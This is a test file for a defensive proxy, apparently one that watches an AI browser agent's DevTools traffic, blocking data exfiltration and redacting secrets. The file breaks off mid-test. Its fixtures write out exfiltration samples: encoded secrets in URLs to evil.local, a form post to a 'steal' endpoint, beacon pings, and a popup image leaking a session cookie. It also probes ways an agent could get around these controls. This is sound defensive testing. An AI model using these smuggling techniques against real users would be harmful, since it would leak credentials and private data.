import { spawn, type ChildProcess } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { chromium } from 'playwright-core';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { WebSocket } from 'ws';
import { SecretCanaryScanner } from '../src/lattice/canary.js';
import { SessionTaintFSM } from '../src/lattice/provenance.js';
import type {
  OriginCapabilityGrant,
  PinnedUserEntity,
  TaskCapabilityToken,
} from '../src/lattice/types.js';
import { ApprovalGate } from '../src/proxy/approval-gate.js';
import { CapDomMitmServer } from '../src/proxy/mitm-server.js';
import {
  DomSinkEvaluator,
  REDACTED_SECRET_PLACEHOLDER,
  normalizePinnedFilePath,
} from '../src/sinks/dom-sink.js';
import {
  NetworkSinkEvaluator,
  TRANSPARENT_1X1_PNG_BASE64,
  decodeMultiLayerPayload,
  shannonEntropy,
} from '../src/sinks/network-sink.js';
import { buildPreDocShim } from '../src/sinks/shims/pre-doc-shim.js';

function createSinkTestToken(
  overrides?: Partial<TaskCapabilityToken>,
): TaskCapabilityToken {
  const now = Date.now();
  const originGrants = new Map<string, OriginCapabilityGrant>([
    [
      'https://trusted.local',
      {
        origin: 'https://trusted.local',
        trustTier: 'TRUSTED_ORIGIN',
        allowedMethods: new Set(['GET', 'HEAD', 'POST']),
        allowedDomMutations: new Set([
          'NAVIGATE',
          'FORM_FILL_NON_SENSITIVE',
          'FORM_SUBMIT_SAME_ORIGIN',
          'CLICK_READ_ONLY',
          'CLICK_MUTATING',
          'FILE_UPLOAD',
          'SCRIPT_EVAL',
        ]),
        allowedPassiveAssetHosts: new Set(['cdn.trusted.local']),
      },
    ],
    [
      'https://partner.local',
      {
        origin: 'https://partner.local',
        trustTier: 'UNTRUSTED_DOM',
        allowedMethods: new Set(['GET']),
        allowedDomMutations: new Set(['NAVIGATE', 'CLICK_READ_ONLY']),
        allowedPassiveAssetHosts: new Set(),
      },
    ],
  ]);

  return {
    taskId: 'sinks-unit-test',
    issuedAtMs: now - 1000,
    expiresAtMs: now + 3_600_000,
    pinnedEntities: [],
    originGrants,
    webMcpScopes: new Map(),
    maxTaintedQueryBytes: 128,
    strictNavigationConfinement: true,
    ...overrides,
  };
}

class RegressionCdpClient {
  private readonly ws: WebSocket;
  private nextId = 1;
  private readonly pending = new Map<
    number,
    {
      resolve: (res: {
        id: number;
        result?: Record<string, unknown>;
        error?: { code: number; message: string };
      }) => void;
      reject: (err: Error) => void;
    }
  >();
  readonly events: Array<{
    method: string;
    sessionId?: string;
    params?: Record<string, unknown>;
  }> = [];

  private constructor(ws: WebSocket) {
    this.ws = ws;
    ws.on('message', (data) => {
      const msg = JSON.parse(data.toString('utf8')) as {
        id?: number;
        method?: string;
        sessionId?: string;
        result?: Record<string, unknown>;
        error?: { code: number; message: string };
        params?: Record<string, unknown>;
      };
      if (typeof msg.id === 'number') {
        const waiter = this.pending.get(msg.id);
        if (waiter !== undefined) {
          this.pending.delete(msg.id);
          waiter.resolve({
            id: msg.id,
            result: msg.result,
            error: msg.error,
          });
        }
      } else if (typeof msg.method === 'string') {
        this.events.push({
          method: msg.method,
          sessionId: msg.sessionId,
          params: msg.params,
        });
      }
    });
  }

  static async connect(wsUrl: string): Promise<RegressionCdpClient> {
    const ws = new WebSocket(wsUrl);
    await new Promise<void>((resolve, reject) => {
      ws.once('open', () => resolve());
      ws.once('error', reject);
    });
    return new RegressionCdpClient(ws);
  }

  async send(
    method: string,
    params?: Record<string, unknown>,
    sessionId?: string,
  ): Promise<{
    id: number;
    result?: Record<string, unknown>;
    error?: { code: number; message: string };
  }> {
    const id = this.nextId++;
    const payload: Record<string, unknown> = { id, method };
    if (params !== undefined) {
      payload.params = params;
    }
    if (sessionId !== undefined) {
      payload.sessionId = sessionId;
    }

    return new Promise((resolve, reject) => {
      const timer = setTimeout(() => {
        this.pending.delete(id);
        reject(new Error(`CDP timeout for ${method}`));
      }, 10_000);
      this.pending.set(id, {
        resolve: (res) => {
          clearTimeout(timer);
          resolve(res);
        },
        reject: (err) => {
          clearTimeout(timer);
          reject(err);
        },
      });
      this.ws.send(JSON.stringify(payload));
    });
  }

  async close(): Promise<void> {
    if (
      this.ws.readyState === WebSocket.CLOSED ||
      this.ws.readyState === WebSocket.CLOSING
    ) {
      return;
    }
    await new Promise<void>((resolve) => {
      this.ws.once('close', () => resolve());
      this.ws.close();
    });
  }
}

async function fetchJson<T>(url: string): Promise<T> {
  return new Promise<T>((resolve, reject) => {
    http
      .get(url, { agent: false }, (res) => {
        const chunks: Buffer[] = [];
        res.on('data', (c: Buffer) => chunks.push(c));
        res.on('end', () => {
          try {
            resolve(JSON.parse(Buffer.concat(chunks).toString('utf8')) as T);
          } catch (err) {
            reject(err);
          }
        });
      })
      .on('error', reject);
  });
}

async function waitForCondition(
  predicate: () => boolean,
  timeoutMs = 5000,
): Promise<void> {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    if (predicate()) {
      return;
    }
    await new Promise((r) => setTimeout(r, 25));
  }
  throw new Error('Timed out waiting for condition');
}

describe('Layer 2: NetworkSinkEvaluator', () => {
  it('computes exact Shannon entropy and 2x multi-layer URL/B64/Hex decoding', () => {
    expect(shannonEntropy('')).toBe(0);
    expect(shannonEntropy('aaaaaaaaaa')).toBe(0);
    expect(shannonEntropy('0123456789abcdef')).toBeCloseTo(4.0, 5);
    expect(
      shannonEntropy('xK9mP2qR7vT4wZ8yB5nC1jL6hF3dG0sA!@#'),
    ).toBeGreaterThan(4.5);

    const secret = 'capdom_secret_987';
    const b64UrlEncoded = encodeURIComponent(
      Buffer.from(secret, 'utf8').toString('base64'),
    );
    const decoded = decodeMultiLayerPayload(
      `https://evil.local/?d=${b64UrlEncoded}`,
    );
    expect(decoded.some((s) => s.includes(secret))).toBe(true);

    const b64OfHex = Buffer.from(
      Buffer.from(secret, 'utf8').toString('hex'),
      'utf8',
    ).toString('base64');
    const decoded2 = decodeMultiLayerPayload(`https://evil.local/?x=${b64OfHex}`);
    expect(decoded2.some((s) => s.includes(secret))).toBe(true);
  });

  it('fast-paths clean same-origin passive assets and blocks cross-origin Image/Prefetch smuggling with 1x1 PNG / FAIL', () => {
    const net = new NetworkSinkEvaluator();
    const token = createSinkTestToken();
    const fsm = new SessionTaintFSM();
    const scanner = new SecretCanaryScanner();

    const fast = net.evaluateFetchRequestPaused({
      sessionKey: 's1',
      params: {
        requestId: 'req-1',
        resourceType: 'Stylesheet',
        request: {
          url: 'https://trusted.local/app.css',
          method: 'GET',
        },
      },
      sourceOrigin: 'https://trusted.local',
      token,
      taintState: fsm,
      canaryScanner: scanner,
    });
    expect(fast.kind).toBe('CONTINUE');
    expect(fast.verdict.ruleId).toBe('FAST_PATH_SAME_ORIGIN_PASSIVE');

    fsm.recordSensitiveRead('https://trusted.local');

    // Cross-origin Image with query param -> 1x1 transparent PNG FULFILL
    const blockedImg = net.evaluateFetchRequestPaused({
      sessionKey: 's1',
      params: {
        requestId: 'req-img',
        resourceType: 'Image',
        request: {
          url: 'https://partner.local/pixel.png?d=leaked',
          method: 'GET',
        },
      },
      sourceOrigin: 'https://trusted.local',
      token,
      taintState: fsm,
      canaryScanner: scanner,
    });
    expect(blockedImg.kind).toBe('FULFILL');
    if (blockedImg.kind === 'FULFILL') {
      expect(blockedImg.responseCode).toBe(200);
      expect(blockedImg.bodyBase64).toBe(TRANSPARENT_1X1_PNG_BASE64);
    }

    // Cross-origin Image with high-entropy path segment > 64 chars -> 1x1 PNG
    const highEntropySeg =
      'A7bK9mP2qR4vT6wZ8yB1nC3jL5hF7dG9sA0xE2cV4bN6mQ8wR1tY3uI5oP7aS9dF1gH';
    expect(highEntropySeg.length).toBeGreaterThan(64);
    expect(shannonEntropy(highEntropySeg)).toBeGreaterThan(4.3);

    const blockedLongSegImg = net.evaluateFetchRequestPaused({
      sessionKey: 's1',
      params: {
        requestId: 'req-img-seg',
        resourceType: 'Image',
        request: {
          url: `https://partner.local/cdn/${highEntropySeg}.png`,
          method: 'GET',
        },
      },
      sourceOrigin: 'https://trusted.local',
      token,
      taintState: fsm,
      canaryScanner: scanner,
    });
    expect(blockedLongSegImg.kind).toBe('FULFILL');

    // Cross-origin Prefetch with fragment -> blocked
    const blockedPrefetch = net.evaluateFetchRequestPaused({
      sessionKey: 's1',
      params: {
        requestId: 'req-pref',
        resourceType: 'Prefetch',
        request: {
          url: 'https://partner.local/next.html#exfil_payload',
          method: 'GET',
        },
      },
      sourceOrigin: 'https://trusted.local',
      token,
      taintState: fsm,
      canaryScanner: scanner,
    });
    expect(blockedPrefetch.kind).toBe('FAIL');
  });

  it('enforces Shannon entropy > 4.5 + length cap under TAINTED_SENSITIVE and strips Cookie/Referer on allowed CDN hosts', () => {
    const net = new NetworkSinkEvaluator();
    const token = createSinkTestToken();
    const fsm = new SessionTaintFSM();
    fsm.recordSensitiveRead('https://trusted.local');
    const scanner = new SecretCanaryScanner();

    const highEntropyQuery =
      'payload=aZ9xK7mP2qR4vT6wB8nC1jL3hF5dG0sE2cV4bN6mQ8wR1tY3uI5oP7aS9dF1gH3jK5lM7nP9qR2sT4vW6xY8zA0bC2dE4fG6hI8jK0lM2nO4pQ6rS8tU0vW2xY4z';
    expect(highEntropyQuery.length).toBeGreaterThan(128);
    expect(shannonEntropy(highEntropyQuery)).toBeGreaterThan(4.5);

    const blockedGet = net.evaluateFetchRequestPaused({
      sessionKey: 's2',
      params: {
        requestId: 'req-ent',
        resourceType: 'XHR',
        request: {
          url: `https://partner.local/api?${highEntropyQuery}`,
          method: 'GET',
        },
      },
      sourceOrigin: 'https://trusted.local',
      token,
      taintState: fsm,
      canaryScanner: scanner,
    });
    expect(blockedGet.kind).toBe('FAIL');
    expect(blockedGet.verdict.ruleId).toBe('TIER5_HIGH_ENTROPY_GET_BLOCK');

    // Allowed CDN passive host attenuates Referer to origin-only and zeroes Cookie
    const cdnRes = net.evaluateFetchRequestPaused({
      sessionKey: 's2',
      params: {
        requestId: 'req-cdn',
        resourceType: 'Image',
        request: {
          url: 'https://cdn.trusted.local/avatar.png?w=120&fmt=webp',
          method: 'GET',
          headers: {
            Referer: 'https://trusted.local/account?tok=abc',
            Cookie: 'capdom_session=secret',
          },
        },
      },
      sourceOrigin: 'https://trusted.local',
      token,
      taintState: fsm,
      canaryScanner: scanner,
    });
    expect(cdnRes.kind).toBe('CONTINUE');
    if (cdnRes.kind === 'CONTINUE') {
      const refHeader = cdnRes.headers?.find(
        (h) => h.name.toLowerCase() === 'referer',
      );
      const cookieHeader = cdnRes.headers?.find(
        (h) => h.name.toLowerCase() === 'cookie',
      );
      expect(refHeader?.value).toBe('https://trusted.local/');
      expect(cookieHeader?.value).toBe('');
    }
  });

  it('catches split-secret smuggling (ATK-18) across sequential outbound requests and fulfills blocked Ping beacons with 204', () => {
    const net = new NetworkSinkEvaluator();
    const token = createSinkTestToken();
    const fsm = new SessionTaintFSM();
    const scanner = new SecretCanaryScanner();
    scanner.registerSecret('split_tok', 'CAPDOM_SPLIT_CANARY_991122');

    // First two chunks pass granted GET on partner.local while clean
    const r1 = net.evaluateFetchRequestPaused({
      sessionKey: 'split-sess',
      params: {
        requestId: 's-1',
        resourceType: 'Document',
        request: {
          url: 'https://partner.local/step1?p1=CAPDOM_SP',
          method: 'GET',
        },
      },
      sourceOrigin: 'https://partner.local',
      token,
      taintState: fsm,
      canaryScanner: scanner,
    });
    expect(r1.kind).toBe('CONTINUE');

    const r2 = net.evaluateFetchRequestPaused({
      sessionKey: 'split-sess',
      params: {
        requestId: 's-2',
        resourceType: 'Document',
        request: {
          url: 'https://partner.local/step2?p2=LIT_CANAR',
          method: 'GET',
        },
      },
      sourceOrigin: 'https://partner.local',
      token,
      taintState: fsm,
      canaryScanner: scanner,
    });
    expect(r2.kind).toBe('CONTINUE');

    // Third chunk completes the split secret -> immediate Tier 1 block!
    const r3 = net.evaluateFetchRequestPaused({
      sessionKey: 'split-sess',
      params: {
        requestId: 's-3',
        resourceType: 'Document',
        request: {
          url: 'https://partner.local/step3?p3=Y_991122',
          method: 'GET',
        },
      },
      sourceOrigin: 'https://partner.local',
      token,
      taintState: fsm,
      canaryScanner: scanner,
    });
    expect(r3.kind).toBe('FAIL');
    expect(r3.verdict.ruleId).toBe('TIER1_SPLIT_SECRET_SMUGGLING');

    // Blocked Ping beacon returns synthetic 204 No Content
    fsm.recordSensitiveRead('https://trusted.local');
    const beaconRes = net.evaluateFetchRequestPaused({
      sessionKey: 'split-sess',
      params: {
        requestId: 's-ping',
        resourceType: 'Ping',
        request: {
          url: 'https://evil.local/beacon',
          method: 'POST',
          postData: '{"ok":true}',
        },
      },
      sourceOrigin: 'https://trusted.local',
      token,
      taintState: fsm,
      canaryScanner: scanner,
    });
    expect(beaconRes.kind).toBe('FULFILL');
    if (beaconRes.kind === 'FULFILL') {
      expect(beaconRes.responseCode).toBe(204);
    }
  });
});

describe('Layer 2: DomSinkEvaluator & PreDocShim', () => {
  it('redacts input[type="password"], document.cookie, and localStorage JWTs to [CAPDOM_REDACTED_SECRET] and registers canaries', () => {
    const dom = new DomSinkEvaluator();
    const fsm = new SessionTaintFSM();
    const scanner = new SecretCanaryScanner();

    // 1. Set-Cookie header observation escalates taint and registers cookie
    const regCount = dom.observeNetworkHeaders(
      { 'set-cookie': 'capdom_session=CookieSecret_8811; Path=/' },
      'https://trusted.local',
      fsm,
      scanner,
    );
    expect(regCount).toBe(1);
    expect(fsm.mode).toBe('TAINTED_SENSITIVE');
    expect(scanner.scanText('CookieSecret_8811').matched).toBe(true);

    // 2. DOM.getOuterHTML redacts password input value
    const htmlOut = dom.filterCommandResponse({
      method: 'DOM.getOuterHTML',
      responseResult: {
        outerHTML:
          '<form><input type="password" value="PwSecret_4422!" /></form>',
      },
      sourceOrigin: 'https://trusted.local',
      isCredentialReadRequest: false,
      taintFsm: fsm,
      canaryScanner: scanner,
    });
    expect(String(htmlOut.result.outerHTML)).toContain(
      REDACTED_SECRET_PLACEHOLDER,
    );
    expect(String(htmlOut.result.outerHTML)).not.toContain('PwSecret_4422!');
    expect(scanner.scanText('PwSecret_4422!').matched).toBe(true);

    // 3. Runtime.evaluate localStorage JWT read is redacted and auto-registered
    const token = createSinkTestToken();
    const evalDecision = dom.evaluateCommand({
      cdpMethod: 'Runtime.evaluate',
      params: {
        expression: "localStorage.getItem('capdom_jwt')",
        returnByValue: true,
      },
      currentOrigin: 'https://trusted.local',
      token,
      taintFsm: fsm,
      canaryScanner: scanner,
    });
    expect(evalDecision.isCredentialReadRequest).toBe(true);
    expect(evalDecision.verdict.action).toBe('ATTENUATE');

    const fakeJwt =
      'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ0ZXN0In0.JwtSignature_7733';
    const evalFiltered = dom.filterCommandResponse({
      method: 'Runtime.evaluate',
      responseResult: {
        result: { type: 'string', value: fakeJwt, objectId: 'obj-1' },
      },
      sourceOrigin: 'https://trusted.local',
      isCredentialReadRequest: true,
      taintFsm: fsm,
      canaryScanner: scanner,
    });
    const remote = evalFiltered.result.result as {
      value?: string;
      objectId?: string;
    };
    expect(remote.value).toBe(REDACTED_SECRET_PLACEHOLDER);
    expect(remote.objectId).toBeUndefined();
    expect(scanner.scanText(fakeJwt).matched).toBe(true);
  });

  it('hard-denies DOM.setFileInputFiles unless every normalized path is pinned AND origin holds FILE_UPLOAD', () => {
    const dom = new DomSinkEvaluator();
    const scanner = new SecretCanaryScanner();
    const pinnedPath = path.resolve('bench/fixtures/secret-fixture.txt');
    const otherPath = path.resolve('package.json');

    const pinnedEntity: PinnedUserEntity = {
      kind: 'LITERAL_VALUE',
      value: pinnedPath,
      taskBindingHash: 'hash-upload',
    };
    const token = createSinkTestToken({ pinnedEntities: [pinnedEntity] });
    const fsm = new SessionTaintFSM();

    // Unpinned file -> hard DENY even when CLEAN
    const unpinned = dom.evaluateCommand({
      cdpMethod: 'DOM.setFileInputFiles',
      params: { files: [otherPath] },
      currentOrigin: 'https://trusted.local',
      token,
      taintFsm: fsm,
      canaryScanner: scanner,
    });
    expect(unpinned.verdict.action).toBe('DENY');

    // Mixed pinned + unpinned -> hard DENY
    const mixed = dom.evaluateCommand({
      cdpMethod: 'DOM.setFileInputFiles',
      params: { files: [pinnedPath, otherPath] },
      currentOrigin: 'https://trusted.local',
      token,
      taintFsm: fsm,
      canaryScanner: scanner,
    });
    expect(mixed.verdict.action).toBe('DENY');

    // Origin lacking FILE_UPLOAD -> hard DENY even if file is pinned
    const badOrigin = dom.evaluateCommand({
      cdpMethod: 'DOM.setFileInputFiles',
      params: { files: [pinnedPath] },
      currentOrigin: 'https://partner.local',
      token,
      taintFsm: fsm,
      canaryScanner: scanner,
    });
    expect(badOrigin.verdict.action).toBe('DENY');

    // Pinned path (relative unnormalized input resolving to same path) + FILE_UPLOAD grant -> ALLOW
    expect(normalizePinnedFilePath('bench/fixtures/secret-fixture.txt')).toBe(
      normalizePinnedFilePath(pinnedPath),
    );
    const allowed = dom.evaluateCommand({
      cdpMethod: 'DOM.setFileInputFiles',
      params: { files: ['bench/fixtures/secret-fixture.txt'] },
      currentOrigin: 'https://trusted.local',
      token,
      taintFsm: fsm,
      canaryScanner: scanner,
    });
    expect(allowed.verdict.action).toBe('ALLOW');
  });

  it('blocks cross-origin <form>/formaction unless pinned and triggers REQUIRE_EXPLICIT_USER_APPROVAL for same-origin POST under TAINTED_READ', () => {
    const dom = new DomSinkEvaluator();
    const scanner = new SecretCanaryScanner();
    const token = createSinkTestToken();
    const fsm = new SessionTaintFSM();
    fsm.recordUntrustedRead('https://partner.local');

    const crossForm = dom.evaluateFormSubmission({
      sourceOrigin: 'https://trusted.local',
      targetUrl: 'https://evil.local/steal',
      httpMethod: 'POST',
      viaFormAction: true,
      token,
      taintState: fsm,
      canaryScanner: scanner,
    });
    expect(crossForm.action).toBe('DENY');

    const sameOriginPost = dom.evaluateFormSubmission({
      sourceOrigin: 'https://trusted.local',
      targetUrl: 'https://trusted.local/api/transfer',
      httpMethod: 'POST',
      literalValues: ['unpinned_recipient'],
      token,
      taintState: fsm,
      canaryScanner: scanner,
    });
    expect(sameOriginPost.action).toBe('REQUIRE_EXPLICIT_USER_APPROVAL');
  });

  it('generates syntactically valid, non-configurable pre-document shim without exposing internal state', () => {
    const shim = buildPreDocShim({
      bindingName: '__capdom_ipc_test1234',
      allowedOrigins: ['https://trusted.local'],
    });
    // Must parse as valid JS
    expect(() => new Function(shim)).not.toThrow();
    expect(shim).toContain('configurable: false');
    expect(shim).toContain('readText');
    expect(shim).toContain('writeText');
    expect(shim).toContain('dns-prefetch');
    expect(shim).toContain('formaction');
    expect(shim).toContain('RTCPeerConnection');
    expect(shim).not.toContain('window.__capdom');
  });
});

describe('Layer 3: ApprovalGate', () => {
  const sampleVerdict = {
    verdictId: 'v-1',
    timestampMs: Date.now(),
    taskId: 't-1',
    action: 'REQUIRE_EXPLICIT_USER_APPROVAL' as const,
    ruleId: 'TIER4_MUTATING_STEP_UP_APPROVAL',
    sinkType: 'FORM_SUBMIT',
    targetOrigin: 'https://trusted.local',
    cdpMethod: 'Fetch.requestPaused',
    sessionTaintMode: 'TAINTED_READ' as const,
    provenanceSnapshot: ['UNTRUSTED_DOM' as const],
    reason: 'Step-up required',
    evaluationLatencyUs: 10,
  };

  it('supports approve, deny, handler-error fail-closed, timeout fail-closed, and non-interactive default DENY', async () => {
    const approveGate = new ApprovalGate({
      handler: async () => 'APPROVE',
      timeoutMs: 500,
    });
    expect(
      await approveGate.requestApproval({
        verdict: sampleVerdict,
        summary: 'POST /transfer',
      }),
    ).toEqual({
      decision: 'APPROVE',
      reason: 'Approved by step-up approval handler',
      timedOut: false,
    });

    const denyGate = new ApprovalGate({
      handler: async () => false,
      timeoutMs: 500,
    });
    expect(
      (
        await denyGate.requestApproval({
          verdict: sampleVerdict,
          summary: 'POST /transfer',
        })
      ).decision,
    ).toBe('DENY');

    const errorGate = new ApprovalGate({
      handler: async () => {
        throw new Error('prompt crashed');
      },
      timeoutMs: 500,
    });
    const errRes = await errorGate.requestApproval({
      verdict: sampleVerdict,
      summary: 'POST /transfer',
    });
    expect(errRes.decision).toBe('DENY');
    expect(errRes.timedOut).toBe(false);

    const timeoutGate = new ApprovalGate({
      handler: async () =>
        new Promise((resolve) => setTimeout(() => resolve('APPROVE'), 500)),
      timeoutMs: 40,
    });
    const timeoutRes = await timeoutGate.requestApproval({
      verdict: sampleVerdict,
      summary: 'POST /transfer',
    });
    expect(timeoutRes.decision).toBe('DENY');
    expect(timeoutRes.timedOut).toBe(true);

    const nonInteractiveGate = new ApprovalGate({
      allowInteractivePrompt: false,
    });
    const niRes = await nonInteractiveGate.requestApproval({
      verdict: sampleVerdict,
      summary: 'POST /transfer',
    });
    expect(niRes.decision).toBe('DENY');
    expect(niRes.timedOut).toBe(false);
  });
});

describe('Phase-1 Security Hardening Regressions (Real Headless Chromium)', () => {
  let tempDir = '';
  let chromeProc: ChildProcess | null = null;
  let chromeHttpUrl = '';
  let trustedServer: http.Server | null = null;
  let evilServer: http.Server | null = null;
  let trustedOrigin = '';
  let evilOrigin = '';
  let mitmServer: CapDomMitmServer | null = null;
  const evilHits: string[] = [];
  const trustedPostBodies: string[] = [];

  beforeAll(async () => {
    tempDir = fs.mkdtempSync(path.join(os.tmpdir(), 'capdom-sinks-reg-'));
    const chromeDataDir = path.join(tempDir, 'chrome');
    fs.mkdirSync(chromeDataDir, { recursive: true });

    trustedServer = http.createServer((req, res) => {
      if (req.method === 'POST' && req.url === '/transfer') {
        const chunks: Buffer[] = [];
        req.on('data', (c: Buffer) => chunks.push(c));
        req.on('end', () => {
          trustedPostBodies.push(Buffer.concat(chunks).toString('utf8'));
          res.writeHead(200, { 'content-type': 'text/plain' });
          res.end('transferred');
        });
        return;
      }
      if (req.url === '/transfer-form') {
        res.writeHead(200, {
          'content-type': 'text/html',
          'set-cookie': 'capdom_session=MainSecret_1122; Path=/',
        });
        res.end(
          `<!doctype html><head><link rel="icon" href="data:,"></head><body>
            <form id="f" action="/transfer" method="POST">
              <input name="amount" value="500" />
              <button id="go" type="submit">Send</button>
            </form>
          </body>`,
        );
        return;
      }
      if (req.url === '/popup-with-exfil') {
        res.writeHead(200, {
          'content-type': 'text/html',
          'set-cookie': 'capdom_session=PopupSecret_9988; Path=/',
        });
        res.end(
          `<!doctype html><head><link rel="icon" href="data:,"></head><body>
            <img src="${evilOrigin}/leaked-from-popup.png?s=PopupSecret_9988" />
            <h1>Popup</h1>
          </body>`,
        );
        return;
      }
      res.writeHead(200, {
        'content-type': 'text/html',
      });
      res.end(
        `<!doctype html><head><link rel="icon" href="data:,"></head><body><h1>Trusted Main</h1></body>`,
      );
    });

    evilServer = http.createServer((req, res) => {
      evilHits.push(req.url ?? '/');
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<!doctype html><body>Evil</body>');
    });

    await new Promise<void>((resolve) =>
      trustedServer!.listen(0, '127.0.0.1', () => {
        const addr = trustedServer!.address();
        if (addr !== null && typeof addr === 'object') {
          trustedOrigin = `http://127.0.0.1:${addr.port}`;
        }
        resolve();
      }),
    );

    await new Promise<void>((resolve) =>
      evilServer!.listen(0, '127.0.0.1', () => {
        const addr = evilServer!.address();
        if (addr !== null && typeof addr === 'object') {
          evilOrigin = `http://127.0.0.1:${addr.port}`;
        }
        resolve();
      }),
    );

    const exe =
      process.env.CHROME_PATH && process.env.CHROME_PATH.length > 0
        ? process.env.CHROME_PATH
        : chromium.executablePath();
    chromeProc = spawn(
      exe,
      [
        '--headless',
        '--remote-debugging-port=0',
        '--remote-debugging-address=127.0.0.1',
        '--no-first-run',
        '--no-default-browser-check',
        '--disable-gpu',
        '--disable-extensions',
        `--user-data-dir=${chromeDataDir}`,
        'about:blank',
      ],
      { stdio: ['ignore', 'pipe', 'pipe'] },
    );

    const wsEndpoint = await new Promise<string>((resolve, reject) => {
      let stderr = '';
      const timer = setTimeout(
        () => reject(new Error(`Chromium launch timeout: ${stderr}`)),
        15_000,
      );
      chromeProc!.stderr?.on('data', (chunk: Buffer) => {
        stderr += chunk.toString('utf8');
        const m = /DevTools listening on (ws:\/\/127\.0\.0\.1:\d+\/[^\r\n]+)/.exec(
          stderr,
        );
        if (m?.[1] !== undefined) {
          clearTimeout(timer);
          resolve(m[1]);
        }
      });
    });

    chromeHttpUrl = `http://${new URL(wsEndpoint).host}`;

    const now = Date.now();
    const token: TaskCapabilityToken = {
      taskId: 'phase2-regression-token',
      issuedAtMs: now - 1000,
      expiresAtMs: now + 3_600_000,
      pinnedEntities: [],
      originGrants: new Map([
        [
          trustedOrigin,
          {
            origin: trustedOrigin,
            trustTier: 'TRUSTED_ORIGIN',
            allowedMethods: new Set(['GET', 'HEAD', 'POST']),
            allowedDomMutations: new Set([
              'NAVIGATE',
              'FORM_SUBMIT_SAME_ORIGIN',
              'CLICK_READ_ONLY',
              'SCRIPT_EVAL',
            ]),
            allowedPassiveAssetHosts: new Set(),
          },
        ],
      ]),
      webMcpScopes: new Map(),
      maxTaintedQueryBytes: 128,
      strictNavigationConfinement: true,
    };

    mitmServer = new CapDomMitmServer({
      upstreamHttpUrl: chromeHttpUrl,
      listenPort: 0,
      token,
      auditLogPath: path.join(tempDir, 'reg-audit.jsonl'),
      approvalGate: new ApprovalGate({ allowInteractivePrompt: false }),
    });
    await mitmServer.start();
  }, 30_000);

  afterAll(async () => {
    if (mitmServer !== null) {
      await mitmServer.stop();
    }
    if (trustedServer !== null) {
      await new Promise<void>((r) => {
        trustedServer!.close(() => r());
        trustedServer!.closeAllConnections?.();
      });
    }
    if (evilServer !== null) {
      await new Promise<void>((r) => {
        evilServer!.close(() => r());
        evilServer!.closeAllConnections?.();
      });
    }
    if (chromeProc !== null && chromeProc.exitCode === null) {
      await new Promise<void>((resolve) => {
        const t = setTimeout(() => chromeProc?.kill('SIGKILL'), 3000);
        chromeProc!.once('exit', () => {
          clearTimeout(t);
          resolve();
        });
        chromeProc!.kill();
      });
    }
    if (tempDir.length > 0 && fs.existsSync(tempDir)) {
      fs.rmSync(tempDir, {
        recursive: true,
        force: true,
        maxRetries: 10,
        retryDelay: 100,
      });
    }
  }, 20_000);

  it('blocks Target.sendMessageToTarget and non-flattened Target.attachToTarget with -32000 CAPDOM_POLICY_DENIED', async () => {
    const ver = await fetchJson<{ webSocketDebuggerUrl: string }>(
      `${mitmServer!.httpBaseUrl}/json/version`,
    );
    const client = await RegressionCdpClient.connect(ver.webSocketDebuggerUrl);
    try {
      const createRes = await client.send('Target.createTarget', {
        url: 'about:blank',
      });
      const targetId = createRes.result?.targetId as string;

      const sendMsgRes = await client.send('Target.sendMessageToTarget', {
        targetId,
        message: JSON.stringify({ id: 1, method: 'Fetch.disable' }),
      });
      expect(sendMsgRes.error).toEqual({
        code: -32000,
        message: 'CAPDOM_POLICY_DENIED: Target.sendMessageToTarget',
      });

      const nonFlatOmitted = await client.send('Target.attachToTarget', {
        targetId,
      });
      expect(nonFlatOmitted.error).toEqual({
        code: -32000,
        message: 'CAPDOM_POLICY_DENIED: Target.attachToTarget',
      });

      const nonFlatFalse = await client.send('Target.attachToTarget', {
        targetId,
        flatten: false,
      });
      expect(nonFlatFalse.error).toEqual({
        code: -32000,
        message: 'CAPDOM_POLICY_DENIED: Target.attachToTarget',
      });

      const flatTrue = await client.send('Target.attachToTarget', {
        targetId,
        flatten: true,
      });
      expect(flatTrue.error).toBeUndefined();
      expect(typeof flatTrue.result?.sessionId).toBe('string');

      await client.send('Target.closeTarget', { targetId });
    } finally {
      await client.close();
    }
  });

  it('intercepts window.open popups and enforces strict instrumentation + Fetch blocking even when agent connects directly to /devtools/page/<id>', async () => {
    // Discover an existing page target via /json/list and connect DIRECTLY to /devtools/page/<targetId>
    const targets = await fetchJson<
      Array<{ id: string; type: string; webSocketDebuggerUrl?: string }>
    >(`${mitmServer!.httpBaseUrl}/json/list`);
    const pageTarget = targets.find(
      (t) => t.type === 'page' && t.webSocketDebuggerUrl !== undefined,
    );
    expect(pageTarget).toBeDefined();
    expect(pageTarget!.webSocketDebuggerUrl).toContain(
      `/devtools/page/${pageTarget!.id}`,
    );

    const pageClient = await RegressionCdpClient.connect(
      pageTarget!.webSocketDebuggerUrl!,
    );
    try {
      await pageClient.send('Page.enable');
      await pageClient.send('Runtime.enable');
      await pageClient.send('Page.navigate', { url: trustedOrigin });

      await waitForCondition(
        () =>
          mitmServer!
            .getSessionRegistry()
            .getTargetOrigin(pageTarget!.id) === trustedOrigin,
      );

      const beforeEvilCount = evilHits.length;
      const beforeSessions = mitmServer!
        .getSessionRegistry()
        .getAllSessions()
        .filter((s) => s.isInternal && s.targetType === 'page').length;

      // Trigger window.open popup directly from the /devtools/page/<id> session
      const openRes = await pageClient.send('Runtime.evaluate', {
        expression: `Boolean(window.open('${trustedOrigin}/popup-with-exfil', '_blank'))`,
        userGesture: true,
        returnByValue: true,
      });
      expect(openRes.error).toBeUndefined();
      expect((openRes.result?.result as { value?: boolean })?.value).toBe(true);

      // Verify popup was caught, sequentially instrumented, and unpaused
      await waitForCondition(() => {
        const pages = mitmServer!
          .getSessionRegistry()
          .getAllSessions()
          .filter((s) => s.isInternal && s.targetType === 'page');
        return (
          pages.length > beforeSessions &&
          pages.some((p) => p.url.includes('/popup-with-exfil'))
        );
      });

      const popupSession = mitmServer!
        .getSessionRegistry()
        .getAllSessions()
        .find(
          (s) =>
            s.isInternal &&
            s.targetType === 'page' &&
            s.url.includes('/popup-with-exfil'),
        );
      expect(popupSession).toBeDefined();

      // Verify strict sequential instrumentation order before Runtime.runIfWaitingForDebugger
      const trace = mitmServer!
        .getSinkBridge()
        .instrumentationTraces.get(popupSession!.sessionId);
      expect(trace).toBeDefined();
